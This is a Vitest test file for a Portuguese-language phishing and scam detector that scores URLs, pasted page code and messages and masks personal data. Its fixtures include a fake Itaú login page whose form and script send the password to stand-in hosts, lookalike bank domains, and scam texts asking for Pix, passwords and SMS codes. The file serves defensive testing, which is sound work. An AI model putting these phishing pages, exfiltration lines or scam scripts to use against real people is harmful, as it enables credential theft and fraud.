import { describe, expect, it } from 'vitest'
import { mascararDadosPessoais, mascararNomeArquivo } from '../mask.js'
import { analisarUrl, extrairUrls } from '../urlAnalyzer.js'
import { analisarMensagem } from '../messageAnalyzer.js'
import { analisarConteudoPagina } from '../pageContentAnalyzer.js'
import { SINAIS, avaliarRisco, calcularPontuacao } from '../../data/signals.js'

describe('mascaramento', () => {
  it('oculta CPF, telefone, e-mail e chave Pix', () => {
    const { texto, total } = mascararDadosPessoais(
      'CPF 123.456.789-09, tel (21) 99876-5432, mail ana@exemplo.com, chave 123e4567-e89b-12d3-a456-426614174000',
    )
    expect(texto).not.toMatch(/123\.456|99876|ana@|123e4567/)
    expect(total).toBe(4)
  })
  it('não estraga texto comum', () => {
    expect(mascararDadosPessoais('sua conta será bloqueada em 30 minutos').total).toBe(0)
  })
  it('limpa nome de arquivo', () => {
    expect(mascararNomeArquivo('rg 123.456.789-00.png')).toBe('rg •••.png')
  })
})

describe('análise de links', () => {
  it('formato inválido', () => {
    expect(analisarUrl('isso não é link').sinais).toContain('formato_invalido')
  })
  it('link legítimo fica baixo', () => {
    const r = analisarUrl('https://www.itau.com.br')
    expect(r.risco).toBe('baixo')
    expect(r.pontuacao).toBe(0)
    expect(r.sinais).toContain('dominio_conhecido')
  })
  it('o tamanho do link não muda o risco', () => {
    const curto = analisarUrl('https://exemplo.com.br/a')
    const longo = analisarUrl(`https://exemplo.com.br/${'a'.repeat(400)}?pagina=${'b'.repeat(200)}`)
    expect(longo.risco).toBe('baixo')
    expect(longo.pontuacao).toBe(curto.pontuacao)
  })
  it('link encurtado é sinalizado sem virar alto sozinho', () => {
    const r = analisarUrl('https://bit.ly/3xYz')
    expect(r.sinais).toContain('encurtador')
    expect(r.risco).toBe('baixo')
  })
  it('domínio suspeito com isca é médio', () => {
    const r = analisarUrl('https://promocao-relampago.xyz/resgate')
    expect(r.sinais).toEqual(expect.arrayContaining(['dominio_suspeito', 'palavras_isca']))
  })
  it('imitação de instituição conhecida', () => {
    const r = analisarUrl('http://itau-seguranca-validar.xyz/login')
    expect(r.risco).toBe('alto')
    expect(r.sinais).toEqual(expect.arrayContaining(['imitacao_marca', 'sem_https', 'dominio_suspeito', 'palavras_isca']))
  })
  it('erro de digitação e troca de caracteres na marca', () => {
    expect(analisarUrl('https://nubamk.com.br').sinais).toContain('grafia_semelhante')
    expect(analisarUrl('https://bradesc0.com').sinais).toContain('grafia_semelhante')
  })
  it('não confunde palavra comum com marca', () => {
    expect(analisarUrl('https://receitas.com.br/bolo').sinais).toEqual([])
  })
  it('IP, punycode, "@" e caracteres codificados', () => {
    expect(analisarUrl('http://192.168.0.10/conta').sinais).toContain('ip_no_endereco')
    expect(analisarUrl('https://itaú.com.br').sinais).toContain('caracteres_incomuns')
    const arroba = analisarUrl('https://www.bb.com.br@login-bb.xyz/acesso')
    expect(arroba.sinais).toEqual(expect.arrayContaining(['credenciais_no_endereco', 'imitacao_marca']))
    expect(arroba.risco).toBe('critico')
    expect(analisarUrl('https://site.example/a%2Fb%3Ac').sinais).toContain('caracteres_codificados')
  })
  it('subdomínios excessivos', () => {
    expect(analisarUrl('https://conta.acesso.seguro.login.exemplo.com').sinais).toContain('subdominios_excessivos')
  })
  it('redirecionamento para outro domínio e em cadeia', () => {
    const simples = analisarUrl('https://www.google.com/url?q=https://premio-entrega.example/resgate')
    expect(simples.sinais).toContain('redirecionamento_externo')
    expect(simples.redirecionaPara).toEqual(['premio-entrega.example'])
    const cadeia = analisarUrl('https://t.ly/r?u=https%3A%2F%2Fa.example%2Fgo%3Fnext%3Dhttps%3A%2F%2Fb-pix.xyz%2F')
    expect(cadeia.sinais).toEqual(expect.arrayContaining(['redirecionamento_externo', 'redirecionamento_cadeia', 'encurtador']))
    expect(cadeia.risco).toBe('alto')
  })
  it('HTTP sozinho é só contexto', () => {
    const r = analisarUrl('http://wikipedia.org')
    expect(r.sinais).toEqual(['sem_https'])
    expect(r.risco).toBe('baixo')
  })
  it('extrai links de texto', () => {
    expect(extrairUrls('clique em www.site.xyz/a, ou bit.ly/x.')).toEqual(['www.site.xyz/a', 'bit.ly/x'])
  })
})

describe('análise do conteúdo da página (código colado)', () => {
  const PAGINA_FALSA = `<html><title>Itaú - Acesse sua conta</title><body><h1>Itaú</h1>
    <form action="https://coleta.example/p.php"><input name="cpf"><input type="password" name="senha"></form>
    <script>document.addEventListener('keydown', e => {}); fetch('https://x.example', { body: senha })</script>
    <iframe src="https://y.example" width="0" height="0"></iframe>
    <a href="http://itau-premio.xyz/login">ver</a></body></html>`

  it('encontra login falso, coleta de dados, script e iframe', () => {
    const r = analisarConteudoPagina(PAGINA_FALSA, { host: 'itau-seguranca.xyz' })
    expect(r.sinais).toEqual(
      expect.arrayContaining(['formulario_senha', 'coleta_dados_sensiveis', 'login_falso', 'formulario_externo', 'script_suspeito', 'iframe_oculto', 'links_suspeitos_pagina']),
    )
  })
  it('link + conteúdo de phishing chega a crítico', () => {
    const url = analisarUrl('https://itau-seguranca.xyz/login')
    const conteudo = analisarConteudoPagina(PAGINA_FALSA, { host: url.host })
    expect(avaliarRisco([...url.sinais, ...conteudo.sinais]).risco).toBe('critico')
  })
  it('página oficial com login não é login falso', () => {
    const r = analisarConteudoPagina('<title>Itaú</title><form action="/entrar"><input type="password"></form>', { host: 'www.itau.com.br' })
    expect(r.sinais).toEqual(['formulario_senha'])
  })
  it('redirecionamento da página e download de programa', () => {
    const r = analisarConteudoPagina('<meta http-equiv="refresh" content="0;url=https://outro.example/x"><a href="/app/atualizacao.apk">baixar</a>', { host: 'loja.example' })
    expect(r.sinais).toEqual(expect.arrayContaining(['redirecionamento_pagina', 'download_automatico']))
  })
  it('lê o código como texto e mascara dados pessoais', () => {
    const r = analisarConteudoPagina('<p>CPF 123.456.789-09</p><script>alert(1)</script>', { host: 'a.example' })
    expect(r.dadosOcultados).toBe(1)
    expect(r.sinais).toEqual([])
  })
})

describe('pontuação', () => {
  it('cada sinal soma de forma proporcional e o máximo é 100', () => {
    expect(calcularPontuacao(['encurtador'])).toBe(15)
    expect(calcularPontuacao(['encurtador', 'encurtador'])).toBe(15)
    expect(calcularPontuacao(Object.keys(SINAIS))).toBe(100)
  })
  it('crítico exige dois sinais de gravidade alta', () => {
    expect(avaliarRisco(['extorsao', 'transferencia', 'urgencia']).risco).toBe('alto')
    expect(avaliarRisco(['pedido_senha', 'pedido_pix', 'transferencia', 'falsa_identidade']).risco).toBe('alto')
    expect(avaliarRisco(['pedido_senha', 'pedido_codigo', 'falsa_identidade']).risco).toBe('critico')
  })
})

describe('análise de mensagens', () => {
  it('mensagem comum é baixo', () => {
    expect(analisarMensagem('Bom dia! A reunião de amanhã continua às 10h.').risco).toBe('baixo')
  })
  it('promessa de prêmio é baixo, com link suspeito sobe para médio', () => {
    expect(analisarMensagem('Parabéns! Você ganhou um prêmio.').risco).toBe('baixo')
    const r = analisarMensagem('Parabéns! Você ganhou um prêmio. Resgate em https://bit.ly/premio')
    expect(r.risco).toBe('medio')
  })
  it('exemplo do protótipo é alto', () => {
    const r = analisarMensagem('ATENÇÃO: sua conta será bloqueada em 30 minutos. Confirme seus dados e faça uma transferência para liberar o acesso.')
    expect(r.risco).toBe('alto')
    expect(r.pontuacao).toBeGreaterThanOrEqual(45)
    expect(r.sinais).toEqual(expect.arrayContaining(['urgencia', 'ameaca_bloqueio', 'dados_pessoais', 'transferencia']))
  })
  it('falso parente é alto', () => {
    const r = analisarMensagem('Oi mãe, troquei de número. Pode me fazer um pix agora? É urgente')
    expect(r.risco).toBe('alto')
    expect(r.sinais).toEqual(expect.arrayContaining(['falsa_identidade', 'pedido_pix']))
  })
  it('pedido de código', () => {
    expect(analisarMensagem('Me passa o código que chegou no seu SMS').sinais).toContain('pedido_codigo')
  })
  it('extorsão com exigência de pagamento é crítico', () => {
    expect(analisarMensagem('Tenho suas fotos íntimas e vou divulgar se não pagar em bitcoin').risco).toBe('critico')
  })
  it('falso banco pedindo senha e código com link é crítico', () => {
    const r = analisarMensagem('Aqui é da central de segurança do seu banco. Sua conta será bloqueada hoje. Informe sua senha e o código que chegou por SMS em http://banco-valida.xyz')
    expect(r.risco).toBe('critico')
  })
  it('mascara antes de analisar', () => {
    expect(analisarMensagem('meu cpf é 123.456.789-09').totalOcultados).toBe(1)
  })
})
